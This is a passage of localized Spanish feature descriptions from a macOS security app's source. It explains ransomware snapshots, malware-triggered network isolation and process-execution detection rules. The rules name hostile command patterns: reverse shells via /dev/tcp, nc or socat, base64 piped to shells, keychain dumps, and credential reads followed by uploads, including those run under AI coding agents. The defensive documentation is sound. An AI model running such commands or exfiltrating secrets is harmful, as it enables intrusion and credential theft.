                • Instantáneas previas: se crean por defecto cada 6 horas (desactivadas / 1 / 3 / 6 / 12 / 24 horas), con independencia de cualquier detección. Una instantánea tomada tras una detección puede contener ya archivos cifrados.
                • Instantáneas de detección: también se toman cuando se activa el vigilante de señuelos, pero pueden contener archivos cifrados y no se recomiendan como origen de recuperación.
                • Modo de retención: mientras una instantánea de detección sea la más reciente (hasta 7 días), se pausan las nuevas instantáneas previas y la limpieza de las anteriores, para que no se desplace la última generación previa al cifrado.
                • Extracción: con «Recuperación de ransomware…» en el menú, los archivos o carpetas de la instantánea recomendada (la previa más reciente que aún existe) se copian a `~/RoamSwitch-Recovered/<ID de la instantánea>/`. Los archivos existentes nunca se sobrescriben y no hay restauración completa del volumen. La recuperación es siempre manual.
                • Copias tomadas justo antes de una escritura (depósito): mientras el depósito está activado, el contenido original de los archivos de las carpetas protegidas (Documentos, Escritorio, Imágenes, Descargas) se copia en el depósito justo antes de cada reescritura o eliminación. Cuando el espacio libre disminuye durante un ataque, macOS puede eliminar las instantáneas locales (medido en una VM: unos 41 segundos después de empezar una reescritura mayor que el espacio libre). Por eso, para recuperar archivos, sáquelos primero de las copias de la parte superior de la ventana «Recuperación de ransomware…» a `~/RoamSwitch-Recovered/vault/`, y saque de una instantánea los archivos que las copias no cubren. Las instantáneas son solo un complemento.
                • Límites: macOS puede eliminar las instantáneas locales por sí mismo tras unas 24 horas (antes si queda poco espacio libre), y una generación que ya no existe no se puede usar. Extraer archivos requiere que RoamSwitch esté permitido en Acceso total al disco (crear instantáneas no).
                • MCP: la herramienta de solo lectura `get_ransomware_recovery_snapshots` muestra la lista y la recomendación (no puede restaurar nada).
                • Pro: Esta ventana (lista y extracción de archivos) y la herramienta MCP son funciones Pro. La creación de las instantáneas funciona también sin Pro.
                • Cuando falla la creación de una instantánea (`tmutil localsnapshot` falla), el motivo aparece en la ventana «Recuperación de ransomware…» y en lastSnapshotError de `get_ransomware_recovery_snapshots`. Tras tres fallos seguidos se envía una notificación. Desaparece tras un éxito.
                """,
                recommendation: "Mantenga activadas las instantáneas previas. Si nota daños, corte primero la red y extraiga los archivos de la instantánea previa recomendada, no de la de detección."
            ),
            LocalizedEntry(
                id: "feat_runtime_threat_containment",
                title: "Desconexión de red automática al detectar malware con XProtect (Pro)",
                summary: "En el momento en que XProtect, integrado en macOS, detecta o elimina realmente malware, se corta la red con un Air-Gap de emergencia. El corte solo se produce cuando la extensión Endpoint Security de RoamSwitch recibe el evento de detección o eliminación de XProtect. Un bloqueo de Gatekeeper a una app sin firmar no corta la red y no se notifica (queda en el historial de notificaciones).",
                details: """
                • Origen de la señal: el evento de detección o eliminación de XProtect, recibido por la extensión Endpoint Security de RoamSwitch (un evento estructurado con el nombre del malware, la ruta, la versión de firmas y un identificador de incidente). Un evento sin nombre de malware no corta la red. Un incidente la corta una vez.
                • Si la extensión no está en ejecución (antes de aprobarla, macOS anterior a 13): no se corta la red. Como alternativa, una suscripción a `/usr/bin/log stream` lee el registro de decisiones de Gatekeeper, y una línea de veredicto de XProtect (con el nombre de un malware y un archivo) genera una notificación de alta gravedad con ese nombre y ese archivo. Una sola línea del registro nunca corta la red. Si la extensión está en ejecución, una línea del registro espera 60 segundos y, si no llega el evento, genera la misma notificación.
                • Disparador: solo cuando llega el evento anterior se activa la contención Air-Gap (incluido apagar la radio Wi-Fi), con independencia del nivel de confianza de la red.
                • Diferencia con Gatekeeper: los eventos cotidianos de Gatekeeper, como bloquear una compilación sin firmar del propio desarrollador, no se notifican y quedan solo en el historial de notificaciones.
                • Coherencia: comparte la misma lógica de clasificación que la Auditoría de registros de seguridad Mac manual.
                • Es una contención inmediata tras la detección, no un bloqueo previo a la ejecución.
                • Predeterminado: se activa automáticamente al activar Pro por primera vez (con un aviso único de que la desconexión automática está activada). El estado está disponible mediante la herramienta MCP `get_runtime_threat_status`; pruébalo con «Simulación de Air-Gap por detección de malware (prueba)». La extensión Endpoint Security que usa debe estar aprobada en Ajustes del Sistema.
                """,
                recommendation: "Mantenla activada como defensa automática vinculada al propio motor de malware de Apple. Ejecutar con frecuencia tus propias apps sin firmar no la activará, porque un simple bloqueo de Gatekeeper nunca corta la red."
            ),
            LocalizedEntry(
                id: "feat_clickfix_guard",
                title: "Defensa ClickFix — bloqueo automático al detectar comandos sospechosos en Terminal (Pro, desactivada por defecto)",
                summary: "Detecta en el historial del shell la técnica ClickFix, en la que una falsa página de verificación o error te induce a pegar y ejecutar tú mismo un comando, y corta la red para detener un ataque en curso de varias etapas.",
                details: """
                • Vigilado: solo las líneas nuevas añadidas a `~/.zsh_history` y `~/.bash_history` (el historial existente se ignora).
                • Patrones: (1) frases conocidas de reverse shell (compartidas con la comprobación de firma estática), y (2) doble indirección que canaliza contenido decodificado en Base64 directamente a un shell o a `osascript`. Un simple `curl ... | bash`, como el que usan instaladores legítimos como Homebrew, se omite deliberadamente.
                • Respuesta: contención Air-Gap (no se desactiva el Wi-Fi), restaurada automáticamente en un máximo de 10 minutos. La notificación recomienda revisar tu llavero, las contraseñas guardadas en el navegador y tus carteras de criptomonedas.
                • Excepción de instalador conocido: si la URL del comando coincide con un instalador oficial conocido (rustup, Docker, Homebrew, uv/astral, deno, bun o nvm), envía una alerta solo informativa (ℹ️) en lugar de cortar la red, para que una instalación normal de un desarrollador no active el Air-Gap por error.
                • Por qué a posteriori: cuando una línea aparece en el historial, el comando ya se ejecutó, pero cortar la red de inmediato aún puede detener una segunda descarga en curso, una conexión de reverse shell activa, o una exfiltración de credenciales en marcha.
                • Por qué Gatekeeper no puede evitarlo: es tu propio shell legítimo ejecutando exactamente lo que escribiste, así que nada en el proceso en sí parece inusual.
                • Complemento: la protección del portapapeles (feat_secret_leak_auditor) intercepta el comando al copiarlo, cubriendo los pegados en el Editor de scripts, Spotlight y otros lugares además de Terminal.
                • Desactivada por defecto: un corte automático de red impulsado por una heurística relativamente nueva, por lo que es opcional.
                • Cuándo detecta: con la configuración predeterminada de zsh, un comando no se escribe en el archivo de historial hasta que se cierra el shell, así que no se detecta hasta cerrar la pestaña de Terminal (medido; el archivo por sesión `~/.zsh_sessions/*.historynew` que configura Terminal también permanece vacío mientras el shell está abierto). Añadir `setopt INC_APPEND_HISTORY` a `~/.zshrc` permite detectarlo justo después de ejecutarlo. Este límite aparece en el diálogo de activación, en el elemento del menú y en las notas de `get_guard_status`.
                • Comprobación antes de pegar y ajuste de escritura inmediata: cuando está activada, también comprueba lo que copia (solo observa el contador de cambios del portapapeles y lee el texto cuando cambia; el texto no se guarda y una notificación solo lleva el nombre de la regla y los primeros caracteres). Si el texto puede ser un comando peligroso, se le avisa antes de pegarlo, y el botón «Vaciar el portapapeles» de la notificación lo vacía. No se vacía ni se aísla nada automáticamente, porque el comando aún no se ha ejecutado. Desde macOS 15.4 una app necesita permiso para leer el portapapeles; sin él no se lee nada y el estado indica «La comprobación del portapapeles no está permitida». Para el retraso del historial, el elemento de menú «Añadir a ~/.zshrc el ajuste que escribe el historial al instante…» añade `setopt INC_APPEND_HISTORY` con su consentimiento (muestra la línea y el archivo, copia ~/.zshrc a ~/.zshrc.roamswitch-backup antes de escribir y se puede deshacer).
                """,
                recommendation: "Considera activarla si te preocupa que te engañen falsas páginas de error o verificaciones para ejecutar comandos."
            ),
            LocalizedEntry(
                id: "feat_exec_recorder",
                title: "Registro de ejecución de procesos (eslogger, solo notificación, Pro, desactivado por defecto)",
                summary: "Registra qué programas se inician en este Mac mediante la extensión de Endpoint Security de RoamSwitch (o, si no se puede usar, el /usr/bin/eslogger de Apple; macOS 13+) y te avisa cuando un inicio coincide con una combinación sospechosa. Nunca bloquea una ejecución ni corta la red; el registro se queda en este Mac.",
                details: """
                • Cómo funciona: el asistente con privilegios analiza las líneas (JSON) de los inicios de proceso. Provienen de una de dos fuentes y solo funciona una a la vez. Mientras la extensión de Endpoint Security de RoamSwitch (RoamSwitchESClient) ejecuta su cliente (la extensión está aprobada y tiene Acceso total al disco), el asistente lee las líneas que esta escribe, con la forma de eslogger. Si no, ejecuta el eslogger de macOS (`/usr/bin/eslogger exec fork exit`) como proceso hijo y lee su salida. Comprueba el estado cada cinco segundos y cambia solo. En ambos casos es observación a posteriori, no bloqueo previo a la ejecución (eso es otra función).
                • Registro de procesos que abren archivos (opcional, desactivado por defecto, opción de este registrador): el aviso indica el proceso que leyó un archivo de credenciales señuelo o escribió en el archivo de configuración de un agente de IA o en un lugar de inicio automático (PID, padre, comando, firma). El asistente ejecuta para ello dos eslogger más, uno para `open` y otro para `create rename unlink clone copyfile truncate`. eslogger no puede filtrar por ruta y `open` informa de todos los archivos que abre el Mac, así que el asistente solo busca en cada línea las rutas vigiladas, pasa las pocas líneas que coinciden al analizador aislado en un entorno aislado y descarta el resto al instante. Solo se conservan, en memoria y unos tres minutos, los eventos que tocan los archivos vigilados; no se escribe nada en el disco ni se envía. Consume CPU: el de `open` usó cerca del 5 % de un núcleo en la medición con uso normal; el de creaciones, cambios de nombre y borrados recibe muchos menos eventos y casi no añade carga. El asistente mide cada uno por separado y, si la media de cinco minutos de uno se mantiene por encima de su límite, detiene solo ese durante 15 minutos, luego 1 hora y luego 6 horas. El límite es el 12 % de un núcleo para `open` (se cambia en la ventana «Registro de ejecución de procesos») y el 3 % para el otro. El estado y la carga medida se muestran en la ventana «Registro de ejecución de procesos». El permiso de Acceso total al disco es el mismo que el de este registrador. Cuando no se puede nombrar el proceso, el aviso indica el motivo (desactivado, en pausa por carga, aún sin iniciar, no en marcha). Mientras la extensión funciona, el lado de escritura y el lado `open` se deciden por separado y cada uno lee del cliente de la extensión, que solo pasa los eventos de las rutas a vigilar (una regla que busca un nombre se aplica a `open` solo bajo las carpetas de inicio, /Volumes y /private/tmp). El límite se mide con el tiempo de CPU que la extensión dedica a ese registro (no incluye el coste del lado del kernel).
                • Requisitos: macOS 13 o posterior y RoamSwitch permitido en Acceso total al disco. Sin él, la ventana muestra «Registro de ejecución no disponible: permita RoamSwitch en Acceso total al disco (si no aparece, añada /Applications/RoamSwitch.app con «+»)» (o que no se encontró eslogger) y no se hace nada más; no hay recurso a un sondeo constante. No se registran los eventos anteriores a la activación ni al inicio del asistente. La vía de la extensión necesita dos cosas y solo funciona cuando están ambas: (1) en Ajustes del Sistema → General → Ítems de inicio y extensiones, activar «RoamSwitchESClient» en «Extensiones de seguridad de puntos finales» (requiere la contraseña de un administrador; con la aprobación sola, falta el Acceso total al disco); (2) en Ajustes del Sistema → Privacidad y seguridad → Acceso total al disco, activar «com.tetsuharu.RoamSwitch.ESClient.systemextension» (la fila propia de la extensión, que aparece sola en la lista tras la aprobación; requiere la contraseña de un administrador y empieza a funcionar en aproximadamente un minuto); con eslogger, lo que hay que permitir es RoamSwitch (la fila de la app). Mientras la extensión no se pueda usar, el registro funciona con eslogger y la ventana muestra el motivo.
                • Reglas de correlación (solo notifican, silenciosas por defecto, cada una con ID estable y técnica MITRE ATT&CK): shell o intérprete de scripts iniciado directamente por un navegador, Office o app de correo (exec.shell_from_app, T1059); binario sin firmar o con firma ad hoc ejecutado desde /tmp, /private/var/tmp, la carpeta temporal bajo /var/folders, /Users/Shared o con el atributo de cuarentena (exec.untrusted_location, T1204.002); línea `sh -c` que pasa curl/wget a un shell junto con un dato agravante como URL con IP directa, base64, eval, verificación TLS desactivada o un navegador como proceso padre (exec.pipe_to_shell, T1059.004); `osascript -e` que combina do shell script con base64/eval (exec.osascript_obfuscated, T1059.002); `xattr -d com.apple.quarantine` seguido de la ejecución de ese archivo en 15 minutos (exec.quarantine_stripped_then_exec, T1553.001); binario sin firmar o ad hoc iniciado por launchd desde un LaunchAgent/LaunchDaemon escrito en las últimas 24 horas (exec.launchd_untrusted_binary, T1543.001/.004); `security find-generic-password -w` o `dump-keychain` bajo un ancestro que no es un shell ni está firmado por Apple (exec.keychain_access, T1555.001); un intérprete simple distinto de osascript que ejecuta una línea `-c`/`-e`/`-Command` que combina base64/eval con una descarga o una llamada similar a exec (exec.interpreter_inline_obfuscated, T1059); un binario no firmado por Apple ejecutado con DYLD_INSERT_LIBRARIES definido (exec.dyld_insert_libraries, T1574.006); `tmutil deletelocalsnapshots`/`thinlocalsnapshots` ejecutado por algo que no es ni RoamSwitch ni un proceso de Apple (exec.ransomware_recovery_tampering, T1490); una línea de comandos que nombra directamente un archivo de credenciales señuelo colocado por RoamSwitch (como ~/.aws/credentials o ~/.env.backup, reconocido por la marca en su contenido; los archivos reales nunca coinciden y las lecturas mediante una biblioteca quedan para la vigilancia de honeytokens) (exec.honeytoken_path, T1552.001). Otras dos reglas apuntan a herramientas de ataque dirigidas por scripts o agentes de IA (como el backend HexStrike AI): un proceso que busca con which/type 8 o más herramientas de pruebas de penetración distintas en 30 segundos (exec.offensive_tool_inventory, T1595), y un entorno de ejecución de scripts o un agente de programación con IA que inicia 3 o más herramientas distintas de ese tipo en 2 minutos (exec.offensive_tool_burst, T1595). Si una persona escribe los mismos comandos en un terminal, no se marca. Un simple `curl | sh` escrito en Terminal no se marca a propósito. También se marca una shell inversa o de enlace escrita en una línea de comandos `sh -c`, o en un nc, ncat o socat iniciado directamente (exec.reverse_shell_argv, T1059.004): una redirección /dev/tcp o /dev/udp que lleva una shell, una tubería mkfifo conectada a nc, telnet, openssl s_client o ssh, `nc -e <shell>`, socat con exec:<shell>, u openssl s_client canalizado a una shell. Una simple comprobación de puerto como `echo > /dev/tcp/host/22` y el texto que solo menciona estos comandos no se marcan.
                • Shell iniciada por una cuenta de servicio (exec.shell_from_service, T1505.003): se notifica cuando un proceso de servicio web o de aplicación (httpd, nginx, php-fpm, java, tomcat, gunicorn, uwsgi, node y similares), que se ejecuta con una cuenta de servicio (`_www` para el Apache que incluye macOS, `www` para MacPorts, etc.), inicia directamente una shell (sh, bash, zsh, etc.) o un comando de una línea de python, perl, ruby o node (-c / -e). Es la forma en que una web shell ejecuta un comando. Deben coincidir tanto la cuenta como el proceso de servicio, así que un servidor de desarrollo con su propia cuenta, apachectl, brew services y cron no notifican. Para añadir cuentas, ejecute `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.ServiceUsers "nombre,nombre"` y reinicie la app, o desactive y vuelva a activar el registro de ejecución de procesos (el ajuste solo añade a la lista; `_www` se mantiene). Las cuentas de bases de datos como `_mysql` y `_postgres` no están en la lista integrada, porque una base de datos inicia shells por sí misma (archive_command, por ejemplo). No se ve una web shell que ejecuta código dentro del proceso del servidor web sin iniciar un programa. Cuando RoamSwitch pregunte después por «Se cambió un ajuste de detección fuera de la app», pulse «Usar el cambio»; hasta entonces sigue vigente el valor anterior.
                • Datos que salen del Mac desde debajo de un agente de código con IA (exec.agent_sensitive_send y exec.agent_sensitive_then_send, T1048): se notifica cuando un programa de transferencia iniciado bajo un agente de código con IA (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush) envía un archivo que no debe salir del Mac (claves SSH y de la nube, archivos .env, los archivos de inicio de sesión del propio agente, datos del navegador, historial del shell; .env.example, las claves públicas y los archivos .pem no cuentan), o lleva un argumento que parece un secreto. Los programas son curl y wget con cuerpo o subida, scp, sftp, rsync, rclone, s3cmd, mc, aws s3 cp/mv/sync hacia s3:// y aws s3api put-object, gsutil y gcloud storage hacia gs://, az storage blob upload, nc, ncat, socat, telnet y ftp. Enviar un archivo es de gravedad alta (banner); un valor con aspecto de secreto por sí solo es de gravedad media (solo registro). La segunda regla (media) se activa cuando un comando bajo el mismo agente leyó un archivo así y en los 5 minutos siguientes hubo un envío, aunque el envío no nombre ningún archivo (cat ~/.aws/credentials y después curl -d @-). Una cabecera Authorization no cuenta como fuga y un curl GET simple no es un envío. Límites: solo se ven los comandos que el agente inicia como procesos. No se ven las lecturas de archivos del propio agente, lo que envía a su proveedor de modelo, git push ni los entornos de scripts que abren su propio socket (python -c, node -e); los argumentos divididos o codificados pueden esquivar las comprobaciones; un agente cuyo nombre de proceso es node no se reconoce. Solo notificación: la red nunca se aísla.
                • Un túnel ssh sin terminal (exec.ssh_remote_forward, T1572): se notifica con gravedad media (esta regla muestra un aviso incluso en media; nunca activa un Air-Gap ni un bloqueo de puerto) cuando ssh pide un reenvío remoto (-R, RemoteForward) o dinámico (-D, DynamicForward) y el proceso no tiene terminal (macOS informa de que no tiene terminal de control) o lo inició launchd. Un reenvío remoto abre a alguien de fuera un camino hacia este Mac, o hacia la red que hay detrás, a través de la conexión que abrió el propio Mac. Un cortafuegos que solo detiene las conexiones entrantes no lo ve. El mismo ssh -R escrito en Terminal tiene terminal y no se notifica. Los reenvíos locales (-L) no están cubiertos. Límites: los túneles que no son ssh (chisel, frp, ngrok y similares) y un RemoteForward escrito solo en ~/.ssh/config (no aparece en la línea de comandos) no los ve esta regla. Un -R pedido por alguien que entró en este Mac por SSH no inicia ningún programa aquí, así que esta regla no lo ve; la Protección de anomalías de puertos (Pro) lo avisa por la escucha que abre el proceso de la sesión (sshd-session), también en 127.0.0.1.
                • La misma operación una y otra vez bajo un agente de IA (exec.agent_repeat, T1059; opcional, desactivado por defecto): se notifica con gravedad media cuando el mismo tipo de operación se ejecuta muchas veces en poco tiempo bajo un agente de programación con IA. Solo se cuentan ssh, sudo o doas, curl o wget a otro host, la lectura de un archivo de credenciales y git push; la misma operación significa el mismo programa y los mismos argumentos, con mayúsculas, espacios y dígitos unificados (`ssh web01` y `ssh web02` son una). Se cuenta la misma operación, no un fallo: no se mira si cada ejecución funcionó. Para activarlo, ejecute `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.AgentRepeat -bool true`; el número (de 3 a 1000, 6 por defecto) es `RoamSwitch.ExecRule.AgentRepeatCount` y la ventana en segundos (de 30 a 86400, 600 por defecto) es `RoamSwitch.ExecRule.AgentRepeatWindowSecs`. Después reinicie la app, o desactive y vuelva a activar el registro de ejecución de procesos. Los bucles normales, como repetir pruebas o compilaciones, no se cuentan, pero un despliegue en varios hosts o un bucle de espera de un trabajo remoto es la misma operación por los números y sí notifica. Solo notifica; no contiene nada. Cuando RoamSwitch pregunte después por «Se cambió un ajuste de detección fuera de la app», pulse «Usar el cambio»; hasta entonces sigue vigente el valor anterior.
                • Un programa que no es de Apple se ejecuta con el nombre o el identificador de firma de un programa de Apple (exec.name_masquerade, T1036): se notifica cuando el identificador de firma empieza por com.apple. pero el programa no es un binario de plataforma de Apple ni está firmado por el equipo propio de Apple, o cuando un archivo con el nombre de un proceso del sistema (launchd, WindowServer, ...) se ejecuta fuera de las ubicaciones del sistema (high si no está firmado o tiene firma ad hoc, si no medium). No se juzga dentro de las carpetas del sistema, /Applications, /usr/local ni /opt/homebrew.
                • Repeticiones: una coincidencia con la misma regla, el mismo programa y el mismo proceso padre no se vuelve a notificar durante cinco minutos después de la primera. Se sigue registrando y entra en la cronología de incidentes con la marca «(repetición de la misma detección en menos de 5 minutos; no notificada)». En esos cinco minutos se guardan hasta 20 repeticiones de la misma coincidencia.
                • Avisos: una notificación (Pro) más una entrada en la cronología de incidentes (origen execRecorder, acción «solo notificación»). Un aviso nunca activa por sí solo el air-gap ni ningún otro aislamiento.
                • Almacenamiento: JSON Lines segmentado en /Library/Application Support/RoamSwitch/exec_log (solo legible por root: 0700/0600, porque las líneas de comandos pueden contener secretos; la app, el visor y el servidor MCP leen solo a través del helper privilegiado), 200 MB / 14 días por defecto (modificable; las últimas 72 horas se conservan hasta 4 veces el tamaño mientras el disco tenga más del 5 % y 1 GB libres), rotación a prueba de fallos. Los segmentos se encadenan con hashes para detectar segmentos borrados, editados o truncados («Verificar cadena»); es a prueba de manipulaciones evidentes, no infalible. Las variables de entorno nunca se registran, pero los argumentos de la línea de comandos pueden contener secretos.
                • Control de carga: cola acotada que descarta las líneas más antiguas si hay sobrecarga (se cuentan y se muestran), reinicios con espera exponencial y, al desactivarlo, eslogger se detiene por completo.
                • La lista de herramientas de ataque de exec.offensive_tool_inventory y exec.offensive_tool_burst ahora incluye chisel, ligolo, ligolo-ng, suo5, stowaway, iox, venom, mimikatz, certipy, rubeus, kerbrute, bloodhound, sharphound, sliver, havoc, godzilla, behinder, antsword, weevely, fscan, gogo, ehole, oneforall, ksubdomain, dnsx, subzy, tlsx, cdncheck y las herramientas de impacket. frp, nps, ngrok y ssh se han dejado fuera porque se usan a diario. exec.offensive_tool_burst ahora cubre también los programas cuyo ejecutable está en /Users, /tmp, /private/tmp, /var/folders y lugares similares (agentes escritos en Go o Rust que ejecutan ellos mismos las herramientas). Un programa iniciado desde un terminal, ssh o login sigue quedando fuera.
                • Visor y exportación: menú → Protección contra malware → «Registro de ejecución de procesos…» (búsqueda, árbol de procesos, exportación a JSON Lines). Herramientas MCP `search_exec_events` y `get_process_tree` (Pro, solo lectura). Seguridad de la salida: las rutas, argumentos e ID de firma de los procesos pueden ser controlados por un atacante, por lo que las herramientas eliminan los caracteres de control, limitan cada cadena a 300 caracteres, enmascaran como **** los formatos de secretos conocidos y los valores de opciones con nombre secreto, y añaden tras el JSON un segundo bloque de texto que los marca como datos externos no fiables. El texto de búsqueda (`query`) también se compara solo con la línea de comandos ya enmascarada (un valor enmascarado nunca puede encontrarse buscando), debe tener al menos 3 caracteres y las búsquedas de texto tienen un límite de frecuencia por sesión, de modo que no se puede sondear un secreto carácter a carácter. El visor de la propia app busca en su propio registro de forma completa.
                """,
                recommendation: "Actívalo si quieres un historial de ejecuciones para analizar incidentes y concede antes a RoamSwitch el Acceso total al disco. Trata los avisos como pistas que comprobar en el registro, no como prueba de compromiso."
            ),
            LocalizedEntry(
                id: "feat_persistence_monitor_guard",
                title: "Vigilar nuevos registros de inicio automático (LaunchAgent / LaunchDaemon) (Pro)",
                summary: "Vigila en tiempo real los nuevos registros de LaunchAgent / LaunchDaemon y te avisa cuando uno de ellos lanza directamente un shell o un intérprete de scripts, o registra un ejecutable con una firma no válida. También avisa cuando aparece una línea sospechosa en un lugar que se ejecuta solo, como un archivo de arranque del shell.",
                details: """
                • Vigilado: `~/Library/LaunchAgents`, `/Library/LaunchAgents` y `/Library/LaunchDaemons` mediante FSEvents (antirrebote de aproximadamente 1,5 segundos).
                • Criterio: los ladrones de información recientes logran persistencia haciendo que un `/bin/bash` o `/usr/bin/osascript` firmado válidamente por Apple ejecute un script oculto en Base64. Como la firma del propio intérprete es válida, cualquier registro que lance un intérprete puro se trata como sospechoso sin importar la firma, y sus argumentos de script también pasan por la comprobación de firma estática. Los ejecutables sin firmar o con firma no válida también se señalan. Los envoltorios de Homebrew services están exentos.
                • Solo detección: sin el permiso EndpointSecurity, no se puede impedir la escritura del plist. Se evalúa y notifica en aproximadamente 1,5 segundos tras escribirse.
                • También se vigilan (lugares que se ejecutan solos): archivos de arranque del shell (`~/.zshrc`, `~/.zshenv`, `~/.zprofile`, `~/.zlogin`, `~/.zlogout`, `~/.bashrc`, `~/.bash_profile`, `~/.bash_login`, `~/.profile`, `~/.bash_logout`, `~/.config/fish/config.fish`, `~/.config/fish/conf.d/*.fish`, `/etc/zshrc`, `/etc/zshenv`, `/etc/zprofile`, `/etc/zlogin`, `/etc/profile`, `/etc/bashrc`), `~/.ssh/rc` y `/etc/ssh/sshrc`, scripts periódicos (`/etc/periodic/{daily,weekly,monthly}`, `/usr/local/etc/periodic/*`, `/etc/{daily,weekly,monthly}.local`; solo donde existan), las carpetas donde se guardan los hooks de git (`~/.git-templates/hooks`, `~/.config/git/hooks`, los `.git/hooks` de las copias de trabajo hasta cuatro niveles bajo la carpeta personal (como máximo 400) y la carpeta que indica `core.hooksPath`; solo hooks ejecutables, nunca `*.sample`; no se busca dentro de Desktop, Documents, Downloads ni Library, salvo en las carpetas de proyecto que usted registró; un submódulo o un worktree vinculado, cuyo `.git` es un archivo, se sigue hasta su directorio git real (`.git/modules/<nombre>/hooks`, o el `.git/hooks` del repositorio principal que comparte un worktree vinculado), y una carpeta compartida se vigila una sola vez; las copias de trabajo a partir de la 401 no se vigilan, y entonces `get_guard_status` muestra persistenceMonitor como partial y `scopeLimited` en true en sus readers), los hooks de inicio y cierre de sesión (LoginHook / LogoutHook en `/Library/Preferences/com.apple.loginwindow.plist`) y los scripts de Folder Actions (`~/Library/Scripts/Folder Action Scripts` y `/Library/Scripts/Folder Action Scripts`; el AppleScript compilado se lee con osadecompile y los paquetes `.scptd` no se leen). Se comprueban cada 5 segundos; la primera pasada solo registra lo que ya existe y no avisa de nada. `emond` no está cubierto.
                • Archivos de inicio de Python: también se vigilan los archivos que Python ejecuta por sí mismo en cada inicio. Son los archivos `.pth`, `sitecustomize.py` y `usercustomize.py` de las carpetas site de Python y de los entornos virtuales bajo la carpeta personal (se buscan hasta cuatro carpetas de profundidad y de nuevo cada minuto; se omiten Desktop, Documents, Downloads y Library), y el módulo que un archivo `.pth` importa desde su propia carpeta. Solo se avisa de código que lee tres o más tipos de almacenes de credenciales, decodifica datos y los ejecuta directamente, descarga contenido y lo ejecuta directamente, o tiene la forma de una reverse shell; un módulo que oculta sus cadenas no se ve.
                • Criterio (los lugares anteriores): solo se avisa de una línea con forma de reverse shell, de decodificar y ejecutar, de descargar y ejecutar, o de ejecutar un programa de una carpeta temporal (`/tmp`, `/var/folders`, etc.). Una línea nueva normal no genera aviso. Los archivos de arranque del shell, `~/.ssh/rc` y los hooks de git los edita su propietario continuamente, así que una línea sospechosa que ya estaba no se vuelve a avisar, solo una nueva. Un hook de inicio o cierre de sesión se avisa por el mero hecho de estar configurado.
                • Predeterminado: activada por defecto con Pro. Cámbiala en Protección contra malware → «Vigilar nuevos registros de inicio automático (LaunchAgent/Daemon) (Pro)».
                """,
                recommendation: "Si recibes una alerta de registro desconocido, examina el plist que muestra la notificación y elimínalo si no lo reconoces. Justo después de instalar una app legítima, normalmente es inofensivo. Si el aviso es sobre un archivo de arranque o similar, revise la línea que muestra la notificación y elimínela si no la reconoce."
            ),
            LocalizedEntry(
                id: "feat_web_worker_crash_guard",
                title: "Vigilar los fallos de los workers del servidor web (Pro)",
                summary: "Le avisa cuando los workers de nginx, Apache o PHP-FPM fallan repetidamente en poco tiempo. El proceso maestro sustituye cada worker, así que ninguna otra vigilancia lo ve.",
                details: """
                • Vigilado: los registros de errores de nginx, Apache y PHP-FPM (Homebrew y el integrado en macOS) y cualquier `error_log` indicado en la configuración de nginx o PHP-FPM. Cada 5 segundos solo se leen las líneas añadidas desde la última lectura.
                • Criterio: tres cierres en cinco minutos por una señal de fallo (SIGSEGV, SIGABRT, SIGBUS, SIGILL, SIGFPE). SIGKILL y similares no cuentan.
                • Solo notificación: una vez por servidor y hora; no se detiene ni se bloquea nada.
                • Por defecto: activado con Pro.
                • Estado: no hay interruptor; empieza con la app. El número de registros seguidos aparece en la ventana «Ajustes de las reglas de web shells…» del menú. Sin ningún registro que seguir (por ejemplo, un Mac sin servidor web) no se vigila nada, y webWorkerCrashWatch en `get_guard_status` está off (motivo log_not_found). La notificación es solo Pro.
                • Rotación de registros: cuando un registro se sustituye por otro archivo, se acorta, o se vacía en su sitio y se vuelve a escribir (copytruncate), el contenido nuevo se lee desde el principio. Aunque tras un copytruncate haya vuelto a crecer más allá de la posición anterior, un hash de sus primeros 256 bytes lo distingue.
                """,
                recommendation: "Revise el registro de errores con `grep signal` y busque en el registro de accesos, a esas mismas horas, las solicitudes justo antes de cada fallo. Compruebe también si falta alguna corrección de seguridad de nginx o Apache."
            ),
            LocalizedEntry(
                id: "feat_docker_event_guard",
                title: "Detectar contenedores Docker privilegiados y montajes de docker.sock (Pro, desactivada por defecto)",
                summary: "Te avisa, al iniciarse un contenedor, de configuraciones de Docker arriesgadas que pueden llevar a un escape de contenedor, como contenedores iniciados con `--privileged` o con `/var/run/docker.sock` montado.",
                details: """
                • Cómo: cada 20 segundos, `docker ps` encuentra solo los contenedores recién iniciados, y `docker inspect` comprueba su configuración. El formato de detección es idéntico al de la edición de Linux, de modo que ambas plataformas señalan las mismas condiciones.
                • Solo notificación: es una configuración de riesgo, no una vulneración confirmada (un agente de supervisión puede ejecutarse en modo privilegiado a propósito), así que nada se bloquea automáticamente.
                • Desactivada por defecto: la mayoría de los usuarios no usa Docker, así que está desactivada incluso en Pro.
                • Prueba: «⚠️ Simulación de detección de riesgos de Docker (Modo prueba)…» comprueba la vía de notificación sin tocar Docker.
                • Contenedores de Exegol (entorno de pentesting): cuando un contenedor señalado por modo privilegiado u otro motivo lleva etiquetas `org.exegol.*` o usa una imagen oficial de Exegol (`registry.exegol.com/exegol`, `nwodtuhs/exegol`), la notificación añade una línea que lo indica. Ser un contenedor de Exegol nunca basta por sí solo para notificar (mucha gente lo inicia a propósito).
                • Lo que no ve: los contenedores ya en marcha al activarla no se inspeccionan. Comprueba cada 20 segundos, así que un contenedor que arranca y termina entre dos comprobaciones no se ve. Mientras docker no responda (Docker Desktop detenido o no instalado) no se detecta nada, y el elemento del menú muestra ⚠️ y el motivo.
                """,
                recommendation: "Si usas Docker para desarrollo, actívala para detectar pronto los riesgos de escape de contenedor."
            ),
            LocalizedEntry(
                id: "feat_reverse_shell_watch",
                title: "Detección de shell inversa en tiempo real (Pro)",
                summary: "Cada pocos segundos comprueba si la entrada y la salida de una shell o intérprete del usuario con sesión iniciada son una conexión TCP saliente hacia un servidor externo, y avisa de una posible shell inversa. Solo Pro, activada por defecto.",
                details: """
                • Cómo abrirlo: actívelo o desactívelo con el elemento de la barra de menús «🐚/✅ Vigilar shells inversas de forma continua (Pro)».
                • Cómo funciona: cada 4 segundos lee con libproc la lista de procesos y los descriptores de archivo abiertos de cada uno. No ejecuta ningún comando externo como lsof y nunca lee el contenido de la conexión. Si la extensión de red de RoamSwitch está instalada, el proceso que tiene una conexión TCP saliente también se examina de inmediato, en cuanto la extensión ve la conexión. La revisión cada 4 segundos sigue funcionando igual, con o sin la extensión.
